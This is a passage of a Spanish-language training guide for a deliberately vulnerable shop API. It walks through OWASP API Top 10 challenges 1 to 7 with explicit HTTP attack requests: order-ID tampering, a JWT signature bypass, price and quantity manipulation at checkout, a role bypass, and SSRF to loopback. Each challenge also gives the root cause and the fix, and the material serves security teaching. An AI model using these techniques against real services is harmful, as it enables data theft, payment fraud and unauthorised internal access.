# Desafíos de seguridad

OWASP API SECURITY TOP 10:2023

Selecciona un desafío, investiga el escenario y consulta la guía técnica cuando necesites orientación.

## API01:2023 — Autorización incorrecta a nivel de objeto

Desafío 1 de 10

**Autorización incorrecta a nivel de objeto**

### Objetivo del desafío

La tienda permite a los clientes consultar su historial de pedidos y los detalles de sus compras.

**¿Es posible acceder sin autorización a pedidos que pertenecen a otros clientes?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Autenticarse como Alice

Inicia sesión en la tienda con las credenciales de demostración de Alice. Conserva el access_token devuelto por la API para las solicitudes posteriores.

**Petición**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "alice@tech-store.com",
  "password": "AliceDemo!2026"
}
```

**Respuesta**

```text
{
  "access_token": "<ALICE_TOKEN>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "user": {
    "id": 101,
    "email": "alice@tech-store.com",
    "display_name": "Alice Morgan",
    "role": "customer"
  }
}
```

**Resultado esperado:** Alice recibe un JWT válido. Su user.id es 101. El token mostrado es un marcador de posición porque su valor se genera dinámicamente.

##### Paso 2. Consultar los pedidos de Alice

Recupera el historial de pedidos de Alice mediante el mismo endpoint que utiliza la tienda.

**Petición**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "orders": [
    {
      "id": 5001,
      "status": "confirmed",
      "total": "29.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Resultado esperado:** Con los datos iniciales del laboratorio, el historial de Alice contiene el pedido 5001.

##### Paso 3. Consultar un pedido propio

Abre el pedido 5001 desde el historial de Alice para establecer el comportamiento legítimo del endpoint de detalles del pedido.

**Petición**

```text
GET /api/v1/orders/5001 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "order": {
    "id": 5001,
    "customer_id": 101,
    "status": "confirmed",
    "total": "29.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 1,
        "product_id": 1002,
        "quantity": 1,
        "name": "Wireless Mouse",
        "price": "29.00"
      }
    ]
  }
}
```

**Resultado esperado:** El pedido 5001 pertenece al cliente 101 y coincide con el usuario autenticado.

##### Paso 4. Acceder al pedido de otro cliente

Conserva el JWT de Alice sin cambios y modifica únicamente el identificador del pedido de 5001 a 5002. Comprueba si existe un pedido consecutivo y a quién pertenece.

**Petición**

```text
GET /api/v1/orders/5002 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "order": {
    "id": 5002,
    "customer_id": 102,
    "status": "confirmed",
    "total": "229.00",
    "created_at": "2026-01-01T00:00:00Z",
    "items": [
      {
        "id": 2,
        "product_id": 1003,
        "quantity": 1,
        "name": "27-inch Monitor",
        "price": "229.00"
      }
    ]
  }
}
```

**Resultado esperado:** El pedido 5002 pertenece al cliente 102, pero el servidor devuelve sus detalles al usuario 101. Esto demuestra BOLA.

#### Causa raíz

El servidor autentica al solicitante al devolver los detalles del pedido, pero la consulta a la base de datos utiliza solamente el ID del pedido y no lo compara con el customer_id del usuario autenticado.

#### Remediación

Aplica autorización a nivel de objeto en todas las consultas de pedidos: verifica conjuntamente el ID solicitado y el customer_id autenticado; devuelve HTTP 403 o 404 si el cliente no es propietario del pedido o carece de acceso.

#### Verificación después de la corrección

Con el JWT de Alice, GET /api/v1/orders/5002 debe devolver HTTP 403 o 404, mientras que GET /api/v1/orders/5001 debe seguir devolviendo su propio pedido.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API02:2023 — Autenticación incorrecta

Desafío 2 de 10

**Autenticación incorrecta**

### Objetivo del desafío

El equipo de desarrollo valida incorrectamente los JWT en GET /api/v1/orders, el endpoint que utiliza Alice para consultar su historial de pedidos.

**¿Puede Alice aprovechar este fallo de validación para suplantar a otro cliente y acceder a sus pedidos?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Obtener el JWT de Alice

Inicia sesión con las credenciales de demostración de Alice y conserva el JWT real recibido en access_token. Los tokens ilustrativos del paso 3 no sustituyen al token recién emitido.

**Petición**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{
  "email": "alice@tech-store.com",
  "password": "AliceDemo!2026"
}
```

**Respuesta**

```text
{
  "access_token": "<ALICE_TOKEN>",
  "token_type": "Bearer",
  "expires_in": 3600,
  "user": {
    "id": 101,
    "email": "alice@tech-store.com",
    "display_name": "Alice Morgan",
    "role": "customer"
  }
}
```

**Resultado esperado:** Se emite un JWT firmado para el cliente 101.

##### Paso 2. Consultar el historial de pedidos legítimo

Con el JWT de Alice sin modificar, consulta el endpoint de pedidos utilizado por la tienda.

**Petición**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "orders": [
    {
      "id": 5001,
      "status": "confirmed",
      "total": "29.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Resultado esperado:** El historial de Alice incluye el pedido 5001 tras restablecer el laboratorio.

##### Paso 3. Decodificar, modificar y volver a codificar el JWT

Abre la solicitud del paso 2 en Burp Suite Repeater e inspecciona el JWT con JWT Editor. Opcionalmente, utiliza https://jwt.io/ para examinar su estructura; nunca compartas tokens reales ni claves privadas. En JWT Editor, cambia únicamente sub de "101" a "102", conserva las demás declaraciones y aplica el token codificado modificado a la solicitud. NO uses Sign ni generes una nueva firma. Si la extensión modifica la firma original, reconstruye manualmente ORIGINAL_HEADER.BASE64URL(MODIFIED_PAYLOAD).ORIGINAL_SIGNATURE, utilizando el segmento central recodificado sin relleno Base64URL. Confirma que solo ha cambiado el segmento central del JWT en la petición HTTP. Los JWT completos del ejemplo utilizan una clave ficticia y son ilustrativos, no son tokens válidos de la tienda; utiliza el JWT recién emitido por el laboratorio.

**Petición**

```text
ILLUSTRATIVE EXAMPLE — DO NOT SEND TO THE STORE

Original JWT:
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDEiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg

Decoded header:
{
  "alg": "HS256",
  "typ": "JWT"
}

Original decoded payload:
{
  "sub": "101",
  "role": "customer",
  "iss": "super-insecure-tech-store",
  "aud": "tech-store-api",
  "iat": 1795892400,
  "exp": 1795896000
}

Modified payload:
{
  "sub": "102",
  "role": "customer",
  "iss": "super-insecure-tech-store",
  "aud": "tech-store-api",
  "iat": 1795892400,
  "exp": 1795896000
}

Re-encoded JWT with the ORIGINAL SIGNATURE (do not re-sign):
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDIiLCJyb2xlIjoiY3VzdG9tZXIiLCJpc3MiOiJzdXBlci1pbnNlY3VyZS10ZWNoLXN0b3JlIiwiYXVkIjoidGVjaC1zdG9yZS1hcGkiLCJpYXQiOjE3OTU4OTI0MDAsImV4cCI6MTc5NTg5NjAwMH0.kKwEY3yemlQqX5q3M38-rE26q8E71P5VxO-hjR6PfMg

For the lab, replace Authorization: Bearer <ALICE_TOKEN> in the request
with Authorization: Bearer <MODIFIED_JWT> built from the real issued token.
```

**Resultado esperado:** El JWT de prueba contiene sub=102 y conserva los segmentos primero y tercero del token original de Alice. Como se modificó la carga útil, la firma original ya no es válida. El JWT ilustrativo podría haber caducado y no debe utilizarse para probar la API.

##### Paso 4. Solicitar pedidos con el token manipulado

Envía el JWT modificado al endpoint de historial de pedidos utilizado por la tienda.

**Petición**

```text
GET /api/v1/orders HTTP/1.1
Authorization: Bearer <MODIFIED_JWT>
```

**Respuesta**

```text
{
  "orders": [
    {
      "id": 5002,
      "status": "confirmed",
      "total": "229.00",
      "created_at": "2026-01-01T00:00:00Z"
    }
  ]
}
```

**Resultado esperado:** La API responde con HTTP 200 y devuelve el pedido 5002 de Bob pese a que la firma del JWT no es válida.

##### Paso 5. Comparar con un endpoint protegido

Envía exactamente el mismo JWT modificado al endpoint de cuenta para comparar la validación de firmas JWT.

**Petición**

```text
GET /api/v1/account HTTP/1.1
Authorization: Bearer <MODIFIED_JWT>
```

**Respuesta**

```text
{
  "error": "Unauthorized"
}
```

**Resultado esperado:** La API responde con HTTP 401. Esta diferencia confirma que la verificación de firmas JWT falta únicamente en el endpoint de historial de pedidos.

#### Causa raíz

El controlador real de GET /api/v1/orders decodifica las declaraciones del JWT sin verificar la firma, por lo que confía en un sub falsificado. Otros endpoints, incluido /api/v1/account, sí comprueban correctamente la firma.

#### Remediación

Utiliza el mismo verificador criptográfico de JWT en GET /api/v1/orders y en todos los endpoints protegidos, validando firma, emisor, audiencia y caducidad del token.

#### Verificación después de la corrección

Un JWT con la carga útil modificada y una firma inválida debe devolver HTTP 401 desde GET /api/v1/orders. Un JWT válido de Alice debe seguir mostrando únicamente sus pedidos.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API03:2023 — Autorización incorrecta a nivel de propiedades de objeto

Desafío 3 de 10

**Autorización incorrecta a nivel de propiedades del objeto**

### Objetivo del desafío

Alice está completando una compra en Super Insecure Tech Store. Aunque la tienda establece los precios de los productos, el proceso de pago valida incorrectamente las propiedades enviadas por el cliente.

**¿Es posible que Alice modifique el precio de un producto durante el pago y complete la compra por menos del importe anunciado?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Inspeccionar el carrito de Alice

Inicia sesión como Alice e inspecciona su carrito de compras. En el estado inicial del laboratorio contiene un concentrador USB-C (producto 1001) a USD 39.00. La respuesta muestra el objeto completo del carrito en su estado inicial.

**Petición**

```text
GET /api/v1/cart HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "cart": {
    "items": [
      {
        "id": 8001,
        "product_id": 1001,
        "name": "USB-C Hub",
        "quantity": 1,
        "stock": 15,
        "is_limited_edition": 0,
        "max_per_customer": null,
        "price": "39.00"
      }
    ],
    "total": "39.00"
  }
}
```

**Resultado esperado:** El carrito pertenece a Alice y contiene el producto 1001, cantidad 1, precio unitario 39.00 y total USD 39.00.

##### Paso 2. Interceptar la solicitud de pago

Selecciona el método de pago de Alice y captura la solicitud de confirmación con Burp Suite. Tras restablecer el laboratorio, el ID del método de pago de demostración es 1; compruébalo en la interfaz o con GET /api/v1/account/payment-methods antes de enviar una compra. Envía la solicitud a Repeater sin completar el pago en el navegador. Si el carrito contiene otros productos, usa sus identificadores y cantidades reales.

**Petición**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1001,
      "quantity": 1
    }
  ]
}
```

**Resultado esperado:** La solicitud legítima solo especifica producto y cantidad; el cliente no debería tener autorización para establecer el precio. La compra no se confirma hasta que se envía la solicitud.

##### Paso 3. Manipular el precio durante el pago

En Burp Suite Repeater, añade únicamente price: 0.01 al producto del pedido sin cambiar product_id ni quantity. Envía la solicitud una sola vez: un pago exitoso registra un pedido, reduce las existencias y vacía el carrito. El ID previsto es 5003 con los datos restablecidos; de otro modo, utiliza el order_id devuelto por la respuesta.

**Petición**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1001,
      "quantity": 1,
      "price": 0.01
    }
  ]
}
```

**Respuesta**

```text
{
  "order_id": 5003,
  "status": "confirmed",
  "items": [
    {
      "product_id": 1001,
      "name": "USB-C Hub",
      "quantity": 1,
      "price": "0.01",
      "subtotal": "0.01"
    }
  ],
  "total": "0.01",
  "payment": {
    "brand": "Visa",
    "last4": "4242",
    "status": "simulated"
  }
}
```

**Resultado esperado:** HTTP 201. La API confía en el precio proporcionado por Alice y confirma un pedido por USD 0.01 en lugar de los USD 39.00 legítimos.

##### Paso 4. Verificar el pedido almacenado

Recupera el pedido confirmado con el order_id del paso anterior. La fecha de creación es dinámica; <CREATED_AT> representa el valor ISO 8601 devuelto por el servidor. Los ID de pedidos y líneas pueden variar si ya existen compras en la base de datos.

**Petición**

```text
GET /api/v1/orders/5003 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "order": {
    "id": 5003,
    "customer_id": 101,
    "status": "confirmed",
    "total": "0.01",
    "created_at": "<CREATED_AT>",
    "items": [
      {
        "id": 3,
        "product_id": 1001,
        "quantity": 1,
        "name": "USB-C Hub",
        "price": "0.01"
      }
    ]
  }
}
```

**Resultado esperado:** El servidor devuelve el pedido de Alice con el producto a 0.01, confirmando que el importe manipulado se almacenó en la base de datos y no solo se reflejó en la respuesta de pago.

#### Causa raíz

POST /api/v1/cart/checkout acepta la propiedad price proporcionada por el cliente dentro de items y la utiliza para calcular y guardar el total del pedido. El cliente controla una propiedad sensible que debería establecer exclusivamente el servidor.

#### Remediación

Rechaza propiedades inesperadas en el esquema de solicitudes de pago y calcula los precios y totales exclusivamente a partir de los datos de productos confiables del servidor. Nunca aceptes un precio unitario proporcionado por el cliente.

#### Verificación después de la corrección

Si se proporciona price: 0.01, el pago debe rechazar la propiedad o ignorarla y calcular USD 39.00 para el producto 1001. Un pago legítimo sin esa propiedad debe seguir funcionando.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API04:2023 — Consumo de recursos sin restricciones

Desafío 4 de 10

**Consumo de recursos sin restricciones**

### Objetivo del desafío

La tienda permite a los clientes buscar productos en el catálogo.

**¿Es posible provocar un consumo excesivo de recursos mediante la función de búsqueda de productos?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Autenticarse y establecer la línea base de recursos

Inicia sesión como administrador de la tienda. Abre /monitor en la interfaz administrativa y observa CPU, RAM y latencia antes de generar tráfico adicional. Las métricas son reales y varían según el equipo.

**Petición**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"admin@tech-store.com","password":"AdminDemo!2026"}

GET /api/v1/admin/monitor/metrics HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"cpu":2.5,"ram":48.2,"latency":7}
```

**Resultado esperado:** HTTP 200 con valores numéricos de cpu, ram y latency (se muestran cifras ilustrativas). Registra los valores reales de referencia; no consideres las mediciones del ejemplo como garantías.

##### Paso 2. Medir una solicitud normal del catálogo

Solicita una página del catálogo con el tamaño predeterminado en Burp Repeater. Registra la duración y el tamaño de la respuesta y compáralos con las métricas del monitor.

**Petición**

```text
GET /api/v1/products?limit=10 HTTP/1.1
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"total":40000,"limit":10,"offset":0,"has_more":true,"diagnostics":{"latency_ms":1}}
```

**Resultado esperado:** HTTP 200 con 10 productos y un total de 40000 en el laboratorio restablecido. El fragmento JSON omite los registros de productos; latency_ms es ilustrativo. Registra el tiempo transcurrido y los bytes antes de ampliar la solicitud.

##### Paso 3. Aumentar el tamaño permitido de la respuesta

Cambia únicamente el límite de paginación en la misma solicitud, de 10 a 1000; no aumentes la concurrencia al mismo tiempo. Compara los resultados con los valores iniciales.

**Petición**

```text
GET /api/v1/products?limit=1000 HTTP/1.1
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"total":40000,"limit":1000,"offset":0,"has_more":true,"diagnostics":{"latency_ms":5}}
```

**Resultado esperado:** HTTP 200 con 1000 registros de productos. El fragmento omite los productos y muestra una latencia ilustrativa. La respuesta más grande evidencia un tamaño de página controlado por el cliente sin límite estricto, pero no necesariamente un agotamiento de recursos.

##### Paso 4. Observar la carga de búsqueda y comparar métricas

Ejecuta una búsqueda de productos con un tamaño de página grande y, opcionalmente, repítela en un lote pequeño de hasta cuatro solicitudes paralelas. Compara tiempo de respuesta, bytes, CPU, RAM y latencia reales antes, durante y después del lote. Detente cuando hayas obtenido evidencia suficiente.

**Petición**

```text
GET /api/v1/products/search?q=keyboard&limit=1000 HTTP/1.1

GET /api/v1/admin/monitor/metrics HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
```

**Resultado esperado:** La búsqueda responde HTTP 200 y el monitor muestra el coste real de las solicitudes. Informa cualquier cambio observado; el aumento de uso de recursos o la ralentización dependen del entorno y no deben inventarse.

#### Causa raíz

Los listados y búsquedas del catálogo admiten tamaños de página muy grandes controlados por el cliente y cargas de búsqueda sin un presupuesto estricto de recursos impuesto por el servidor.

#### Remediación

Aplica límites máximos de tamaño de página, coste de consulta y tiempo de ejecución, además de un control adecuado de solicitudes y supervisión de recursos.

#### Verificación después de la corrección

Una solicitud que exceda el máximo de página debe rechazarse (por ejemplo, con HTTP 422) o limitarse a un máximo explícito y documentado. Las búsquedas repetidas de forma controlada deben mantenerse dentro de límites definidos de recursos y frecuencia.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API05:2023 — Autorización incorrecta a nivel de función

Desafío 5 de 10

**Autorización incorrecta a nivel de función**

### Objetivo del desafío

Solo los administradores deberían poder gestionar el inventario de productos de la tienda.

**¿Es posible que un cliente modifique las existencias de un producto sin permisos de administrador?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Consultar el producto y registrar las existencias originales

Inicia sesión como Alice para obtener <ALICE_TOKEN>. Recupera el producto 1000 y anota las existencias actuales; la base de datos inicial tiene 20 unidades.

**Petición**

```text
GET /api/v1/products/1000 HTTP/1.1
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":20,"price":"89.00"}}
```

**Resultado esperado:** HTTP 200. El producto 1000 tiene 20 unidades inmediatamente después de Restablecer datos del laboratorio; el fragmento de respuesta muestra únicamente los campos relevantes.

##### Paso 2. Identificar la operación privilegiada de inventario

Inicia sesión como administrador de la tienda y abre Gestión de productos. Captura la solicitud utilizada por el editor para modificar las existencias y envíala a Burp Repeater, sin confirmar el cambio administrativo. Compara el rol necesario para administrar productos con el rol de cliente de Alice.

**Petición**

```text
PATCH /api/v1/products/1000 HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"stock":50}
```

**Resultado esperado:** La interfaz de administración utiliza PATCH /api/v1/products/1000 para editar el inventario. El ejemplo muestra una solicitud legítima de administrador; no la envíes antes de reproducir la evasión con una cuenta de cliente.

##### Paso 3. Repetir la operación administrativa con el JWT de Alice

Conserva el método HTTP, la ruta y el cuerpo JSON, pero sustituye el valor de Authorization por el token de cliente de Alice sin modificar.

**Petición**

```text
PATCH /api/v1/products/1000 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{"stock":50}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":50,"price":"89.00"}}
```

**Resultado esperado:** HTTP 200 en lugar de HTTP 403. El endpoint de actualización de productos verifica que exista un inicio de sesión válido, pero no exige el rol de administrador.

##### Paso 4. Verificar el cambio de inventario no autorizado

Recupera el producto sin credenciales privilegiadas y compara sus existencias con las registradas en el paso 1.

**Petición**

```text
GET /api/v1/products/1000 HTTP/1.1
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1000,"name":"Mechanical Keyboard","stock":50,"price":"89.00"}}
```

**Resultado esperado:** Las existencias almacenadas cambian de 20 a 50 aunque la actualización provino de un cliente. Los ejemplos muestran solo los campos relevantes de la respuesta.

#### Causa raíz

El controlador PATCH del producto valida el JWT, pero permite que identidades autenticadas con rol de cliente ejecuten la operación de actualización de inventario sin comprobar el rol de administrador.

#### Remediación

Aplica autorización a nivel de función tanto en el controlador de la API como en la capa de operaciones; rechaza a los usuarios no administradores antes de realizar cualquier actualización de la base de datos.

#### Verificación después de la corrección

Con el JWT de Alice, PATCH /api/v1/products/1000 con {"stock":50} debe devolver HTTP 403 y una solicitud GET posterior debe mostrar las existencias sin cambios. Un administrador legítimo debe seguir pudiendo actualizar el inventario.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API06:2023 — Acceso sin restricciones a flujos de negocio sensibles

Desafío 6 de 10

**Acceso sin restricciones a flujos de negocio sensibles**

### Objetivo del desafío

La tienda ofrece un producto de edición limitada cuya compra está restringida a una unidad por cliente.

**¿Es posible comprar más unidades de las permitidas?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Confirmar la restricción de compra

Inicia sesión como Alice y recupera el producto 1006 (teclado de edición limitada). Antes de repetir la prueba, utiliza Restablecer datos del laboratorio si Alice ya compró este producto. La base de datos inicial contiene 5 unidades y un límite de una unidad por cliente.

**Petición**

```text
GET /api/v1/products/1006 HTTP/1.1
```

**Respuesta**

```text
{
  "product": {
    "id": 1006,
    "name": "Limited Edition Keyboard",
    "description": "Limited to one per customer",
    "price": "149.00",
    "stock": 5,
    "is_limited_edition": 1,
    "max_per_customer": 1
  }
}
```

**Resultado esperado:** HTTP 200. El producto es de edición limitada y max_per_customer vale 1. La respuesta de ejemplo muestra los campos relevantes; la API también puede devolver image_path.

##### Paso 2. Verificar la restricción del carrito y preparar el pago

Con el carrito de Alice vacío, intenta añadir 2 unidades y observa que el backend aplica el límite. Después añade solo 1 unidad, abre el carrito y selecciona su método de pago. Si el carrito contiene un concentrador USB-C precargado, elimínalo primero para aislar el producto 1006.

**Petición**

```text
POST /api/v1/cart/items HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "product_id": 1006,
  "quantity": 2
}

HTTP/1.1 422 Unprocessable Content

{
  "error": "Limited edition purchase limit"
}

POST /api/v1/cart/items HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "product_id": 1006,
  "quantity": 1
}
```

**Resultado esperado:** Añadir quantity: 2 devuelve HTTP 422. Añadir quantity: 1 devuelve HTTP 200 y deja una unidad en el carrito. Todavía no se ha completado ninguna compra.

##### Paso 3. Manipular la cantidad durante el pago

En el carrito, selecciona el método de pago y captura la solicitud de confirmación con Burp Suite Intercept activado. La solicitud legítima contiene quantity: 1. Envíala a Repeater y cambia únicamente items[0].quantity a 2. No completes primero el pago legítimo: confirmaría el pedido, reduciría las existencias y vaciaría el carrito. El ID de método de pago 1 pertenece a Alice en los datos iniciales; si es diferente, consulta GET /api/v1/account/payment-methods.

**Petición**

```text
POST /api/v1/cart/checkout HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
Content-Type: application/json

{
  "payment_method_id": 1,
  "items": [
    {
      "product_id": 1006,
      "quantity": 2
    }
  ]
}
```

**Respuesta**

```text
{
  "order_id": 5003,
  "status": "confirmed",
  "items": [
    {
      "product_id": 1006,
      "name": "Limited Edition Keyboard",
      "quantity": 2,
      "price": "149.00",
      "subtotal": "298.00"
    }
  ],
  "total": "298.00",
  "payment": {
    "brand": "Visa",
    "last4": "4242",
    "status": "simulated"
  }
}
```

**Resultado esperado:** HTTP 201. Con los datos iniciales, el pedido 5003 registra dos unidades por USD 298.00. El order_id puede variar. El límite se verificó usando quantity 1 almacenado en el carrito, pero el pedido utilizó quantity 2 del cuerpo de la solicitud.

##### Paso 4. Verificar el límite de compra superado

Con el JWT original de Alice, consulta el contador de compras de edición limitada. Compara la cantidad comprada con max_per_customer del paso 1. También puedes consultar GET /api/v1/orders/<ORDER_ID> con el ID devuelto en el pago.

**Petición**

```text
GET /api/v1/account/limited-purchases HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
{
  "purchases": [
    {
      "product_id": 1006,
      "purchased": 2
    }
  ]
}
```

**Resultado esperado:** HTTP 200. purchased: 2 confirma que Alice adquirió dos unidades del producto 1006 a pesar del límite comercial de una unidad por cliente.

#### Causa raíz

El pago comprueba el límite por cliente frente a la cantidad almacenada en el carrito SQLite, pero luego utiliza items[].quantity del cuerpo de la solicitud para crear el pedido y reducir las existencias. Para productos limitados, solo comprueba la cantidad modificada contra las existencias y límites generales, sin volver a contrastarla con max_per_customer.

#### Remediación

Utiliza únicamente cantidades autorizadas por el servidor o vuelve a validar la cantidad efectiva proporcionada por el cliente frente al historial de compras y max_per_customer dentro de la transacción. Conserva las comprobaciones de existencias y el bloqueo del carrito. No confíes en otras propiedades sensibles, como price (API03).

#### Verificación después de la corrección

El pago debe devolver HTTP 409 o 422 cuando una cantidad supere max_per_customer. No debe crear un pedido ni reducir las existencias. Una compra legítima de una sola unidad debe seguir funcionando.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API07:2023 — Falsificación de solicitudes del lado del servidor

Desafío 7 de 10

**Falsificación de solicitudes del lado del servidor**

### Objetivo del desafío

La tienda permite a los administradores importar imágenes de productos desde direcciones URL externas.

**¿Es posible utilizar esta funcionalidad para acceder a servicios internos del servidor?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Autenticarse como administrador y localizar la importación de imágenes

Inicia sesión como administrador de la tienda y abre la función de importación de imágenes del producto 1000. Observa la solicitud HTTP POST que obtiene una imagen desde una URL externa; la solicitud debe incluir el JWT del administrador.

**Petición**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"admin@tech-store.com","password":"AdminDemo!2026"}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"access_token":"<ADMIN_TOKEN>","token_type":"Bearer","expires_in":3600}
```

**Resultado esperado:** HTTP 200 y un JWT del administrador de la tienda. El fragmento de respuesta omite el objeto user; utiliza el token real devuelto en Burp Repeater.

##### Paso 2. Solicitar el portal interno mediante el importador

Modifica el campo URL del POST de importación para apuntar al servicio HTTP de loopback del contenedor. No intentes acceder a recursos fuera del laboratorio aislado.

**Petición**

```text
POST /api/v1/products/1000/image/import HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"url":"http://127.0.0.1:80/"}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"upstream_status":200,"preview":"<!doctype html>...Super Insecure Tech Store Internal Portal...<a href=\"/staff\">Staff directory</a>...","image_saved":false}
```

**Resultado esperado:** HTTP 200. La vista previa revela la página inicial del portal interno y un enlace a /staff. El fragmento de respuesta abrevia el HTML devuelto; no se guarda ninguna imagen.

##### Paso 3. Recuperar el directorio interno de empleados

Utiliza la ruta /staff descubierta en la respuesta anterior con el mismo endpoint de importación y el token de administrador.

**Petición**

```text
POST /api/v1/products/1000/image/import HTTP/1.1
Authorization: Bearer <ADMIN_TOKEN>
Content-Type: application/json

{"url":"http://127.0.0.1:80/staff"}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"status":200,"upstream_status":200,"preview":"{\"organization\":\"Super Insecure Tech Store\",\"department\":\"Internal Operations\",\"employees\":[{\"name\":\"Emily Carter\",\"email\":\"emily.carter@tech-store.com\"},...] }","image_saved":false}
```

**Resultado esperado:** La vista previa contiene un directorio JSON de cuatro empleados ficticios, no una imagen. El fragmento muestra un empleado; la vista previa real también incluye ID, departamentos y otros empleados.

##### Paso 4. Confirmar el acceso del servidor a un recurso interno

Compara la URL interna solicitada con los puertos visibles desde el host. El destino escucha en el puerto 80 del loopback del contenedor y no está expuesto como ruta pública directa; el backend lo solicita en nombre del navegador.

**Petición**

```text
GET /staff HTTP/1.1
Host: 10.10.10.10:8090
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: text/html

<!doctype html>...Super Insecure Tech Store...
```

**Resultado esperado:** El GET directo de /staff en la tienda pública lo gestiona la SPA de React, no el servicio de directorio interno. En cambio, el importador devolvió el JSON interno. Esto demuestra SSRF.

#### Causa raíz

El importador de imágenes obtiene URL HTTP/HTTPS arbitrarias suministradas por el solicitante sin excluir destinos de loopback ni redes privadas, y después devuelve contenido que no es una imagen en la vista previa.

#### Remediación

Permite únicamente orígenes de imágenes aprobados, bloquea destinos loopback, privados y link-local, vuelve a validar DNS y redirecciones y aplica controles de salida de red.

#### Verificación después de la corrección

